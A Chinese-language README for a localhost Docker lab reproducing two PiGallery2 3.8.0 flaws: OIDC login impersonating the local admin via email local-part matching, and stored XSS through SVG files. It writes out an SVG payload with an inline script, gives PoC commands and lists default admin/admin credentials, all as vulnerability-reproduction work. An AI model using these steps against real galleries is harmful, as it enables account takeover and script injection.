# PiGallery2 3.8.0 漏洞复现环境 —— CVE-2026-157907（+ 扩展候选 CVE-2026-157906）

本目录是 **CVE-2026-157907**（PiGallery2 3.5.2 before 4.0.0，`OIDCAuthService` 按邮箱 local-part 映射本地用户 →
OIDC 登录冒充本地管理员，CWE-287，CVSS 8.1）的可复现 Docker 环境与证据交付；同环境顺带复现了单跳扩展检索
选中的同产品候选 **CVE-2026-157906**（gallery 内 SVG 内联下发导致存储型 XSS）。
详细结论、pcap 摘要与边界见 `REPORT-CVE-2026-157907.md` 与 `REPORT-CVE-2026-157906.md`。

| 宿主机端口 | 容器端口 | 组件 | 用途 |
|---|---|---|---|
| 18160 | 80 | PiGallery2 3.8.0（官方 `bpatrik/pigallery2:3.8.0` 基底） | 受影响应用（API `/pgapi`） |
| 18090 | 18090 | 镜像内本地 mock OIDC provider（`/opt/lab/mock-oidc.js`） | 复刻 OIDC provider（discovery/JWKS/authorize/token/userinfo） |

> 镜像只监听 `127.0.0.1`（见下方 `docker run` 的 `-p 127.0.0.1:…`）。**镜像内含默认口令**（PiGallery2 首次启动自动建
> 本地管理员 `admin`/`admin`；mock OIDC provider 无认证），严禁发布到公网或不可信网络。

## 交付物

- `MANIFEST.json` —— 交付契约（镜像 digest、tar 校验和、CVE 条目、nonce、PCAP 绑定）
- `REPORT-CVE-2026-157907.md` —— 种子 CVE 复现报告（结论：**PASS**）
- `REPORT-CVE-2026-157906.md` —— 扩展候选复现报告（结论：**PASS**）
- `poc/cve-2026-157907.py`、`poc/cve-2026-157906.py` —— PoC（末行 `REPRO_VERDICT: PASS ...`）
- `evidence/CVE-2026-157907.pcap`、`evidence/CVE-2026-157906.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- `docs/CVE-2026-157907-nvd-candidates.md` —— 单跳扩展检索（NVD API + CVE.org）候选与复现记录
- 顶层 `*.tar` —— 导出镜像（校验和以 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes` 为准）

## 导入与校验

```bash
sha256sum *.tar          # 与 MANIFEST.json 的 image.tar_sha256 比对
docker load -i *.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'pigallery2:3\.8\.0$' | head -1)
docker image inspect --format '{{.Id}}' "$IMG"     # = MANIFEST.json image.digest
```

## 一键启动

```bash
docker run -d --name pg2-repro -p 127.0.0.1:18160:80 -p 127.0.0.1:18090:18090 "$IMG"
```

就绪检查（首次启动约 5–10 秒；等 `GET /` 返回 200 再跑 PoC）：

```bash
for i in $(seq 1 40); do [ "$(curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:18160/)" = 200 ] && break; sleep 0.5; done
curl --noproxy '*' -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18160/       # 200
curl --noproxy '*' -s http://127.0.0.1:18090/health                                  # ok
curl --noproxy '*' -s http://127.0.0.1:18090/.well-known/openid-configuration | head -c 120
```

镜像内已预置：`/app/data/config/config.json` 中 OIDC 已启用
（`issuerUrl=http://127.0.0.1:18090`、`clientId=pigallery2-lab`、
`redirectUri=http://127.0.0.1:18160/pgapi/auth/oidc/callback`、`strictSecurity=false`、`allowedDomains=[]`、
`autoCreateUser=false`，其余为官方 3.8.0 默认）。启动时 `entrypoint.sh` 会按环境变量
`OIDC_ISSUER_URL` / `OIDC_REDIRECT_URI` 重写这三项；若要换宿主端口，请同时映射 `80` 与 `18090` 并传：

```bash
docker run -d --name pg2-repro -p 127.0.0.1:18160:80 -p 127.0.0.1:18090:18090 \
  -e OIDC_REDIRECT_URI=http://127.0.0.1:18160/pgapi/auth/oidc/callback "$IMG"
```

## 一键验证（漏洞复现）

种子 CVE-2026-157907（PoC 走完整授权码 + PKCE 流程：对照 A 无会话 401 → 对照 B 邮箱 local-part 不匹配被拒
→ 触发 `admin@attacker-mail.test` 得到本地管理员会话 → `GET /pgapi/user/list` 200）：

```bash
python3 poc/cve-2026-157907.py --target 127.0.0.1:18160
# 末行：REPRO_VERDICT: PASS OIDC login with email admin@attacker-mail.test ...

# 带抓包 + nonce 绑定 + 回写 MANIFEST（需要 kit 的 repro-verify.sh）
bash <kit>/scripts/repro-verify.sh poc/cve-2026-157907.py \
     --target 127.0.0.1:18160 --cve CVE-2026-157907 \
     --capture-filter "tcp port 18160 or tcp port 18090" \
     --project . --update-manifest --force
```

扩展候选 CVE-2026-157906（需先把带 `<script>` 的 svg 放进 gallery 文件夹，公告前提即“攻击者把 svg 放进
gallery 目录”；`svg` 在上传黑名单里，所以本路径对应文件已落盘/同步的场景）：

```bash
cat > /tmp/xss-lab.svg <<'EOF'
<?xml version="1.0" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="80">
  <rect width="200" height="80" fill="#fee"/>
  <text x="10" y="40" font-size="16">lab svg</text>
  <script type="text/javascript">document.title='xss-'+document.domain;</script>
</svg>
EOF
docker cp /tmp/xss-lab.svg pg2-repro:/app/data/images/xss-lab.svg

python3 poc/cve-2026-157906.py --target 127.0.0.1:18160
bash <kit>/scripts/repro-verify.sh poc/cve-2026-157906.py \
     --target 127.0.0.1:18160 --cve CVE-2026-157906 \
     --capture-port 18160 --project . --update-manifest --force
```

清理：

```bash
docker rm -f pg2-repro
```

## 默认凭据与配置

- PiGallery2 首次启动（空 DB）自动建本地管理员 `admin` / `admin`（容器日志会提示）。种子 CVE 的攻击**不需要**该口令。
- mock OIDC provider 身份由 `/authorize?mock_user=attacker|control` 选择（PoC 自己带上）：
  - `attacker`：`email=admin@attacker-mail.test`（local-part = 本地管理员用户名），**不返回 `preferred_username`**
  - `control`：`email=no-such-user@attacker-mail.test`（不对应任何本地用户）
- 镜像没有改动 PiGallery2 任何代码（3.8.0 官方编译产物原样），只加本地 mock provider 与预置 config。

## 已知现象（不是坏了）

- 启动日志 `There is no admin in the DB ... created the default admin` 是正常的首次建号。
- 容器内 app→mock provider 的 token/discovery 请求走容器 loopback，宿主抓包看不到；宿主 pcap 里看到的是 PoC 发往
  18160 / 18090 的 HTTP 请求（以及 docker-proxy 转发到 18090 的那一份）。
- 4.0.0（修复版）只作为种子 CVE 的对照在测试期间额外起过（自建镜像，未随本交付）：同一 OIDC 攻击被拒
  （回调 `302 /login?oidcError=denied`，无管理员会话）。
- 扩展候选 157904 / 157905 / 158240 本轮未复现（原因见 `docs/CVE-2026-157907-nvd-candidates.md`）。

## 镜像构建脚本（构建期材料，已归档）

镜像构建与实验层源码（`Dockerfile`、`config.json`、`mock-oidc.js`、`patch-config.js`、`entrypoint.sh`、`build.sh`）不在交付目录内，按流程归档在同级兄弟目录：
`../pigallery2_3.8.0_build/work/`（`work/docker/` + `work/build.sh`，基底 `bpatrik/pigallery2:3.8.0`）。
需要重建时：`bash ../pigallery2_3.8.0_build/work/build.sh`（会产出同名镜像；交付 tar 的 digest 以 `MANIFEST.json` 为准）。
